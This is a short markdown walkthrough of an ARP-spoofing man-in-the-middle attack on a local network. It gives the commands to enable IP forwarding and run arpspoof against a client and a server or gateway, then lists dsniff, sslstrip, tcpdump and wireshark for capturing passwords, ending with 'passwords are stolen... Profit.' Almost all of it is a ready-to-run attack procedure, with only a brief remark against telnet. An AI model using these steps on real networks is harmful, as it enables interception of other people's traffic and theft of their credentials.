### Kill Chain

1. Reconnaissance (plan): who cares
2. Attack: **main in the middle (MitM)**
3. Compromise: dsniff
4. Report: *never use telnet*

## Step 1. IP forwarding

```sh
sysctl -w  net.ipv4.ip_forward=1
```

Or:

```sh
echo 1 > /proc/sys/net/ipv4/ip_forward
```

## Step 2. Cache poison

`server.ip` can be either

- the network *gateway*, if the client is attempting to connect to the internet
- an *IP address*, if the server is on the client's LAN.

```sh
arpspoof -i eth0 -t client.ip server.ip
arpspoof -i eth0 -t server.ip client.ip
```

- `-t` specifies the target. See `man arpspoof`.
- `-i` specifies the interface. The command `ip addr show` lists the available network interfaces.

Optionally, append ` & > /dev/null` to run the jobs in the background and suppress output. 

## Step 3. Packet sniffing

Choose a network analysis utility.

- **dsniff**: high level password sniffing

From Wikipedia: 

> [dsniff] handles FTP, Telnet, SMTP, HTTP, POP, poppass, NNTP, IMAP, SNMP, LDAP, Rlogin, RIP, OSPF, PPTP MS-CHAP, NFS, VRRP, YP/NIS, SOCKS, X11, CVS, IRC, AIM, ICQ, Napster, PostgreSQL, Meeting Maker, Citrix ICA, Symantec pc Anywhere, NAI Sniffer, Microsoft SMB, Oracle SQL*Net, Sybase[,] and Microsoft SQL protocols.

- [**sslstrip**](https://tools.kali.org/information-gathering/sslstrip): could be used to steal website passwords over TLS connections. Fails against HSTS.
- **tcpdump**: low level network logging
- [**wireshark**](https://www.wireshark.org/): easy to use cross-platform GUI.

1. Wait for network activity
2. passwords are stolen
3. ????
4. Profit.

***** 

Sources

- https://null-byte.wonderhowto.com/how-to/hack-like-pro-conduct-simple-man-middle-attack-0147291/
- https://su2.info/doc/arpspoof.php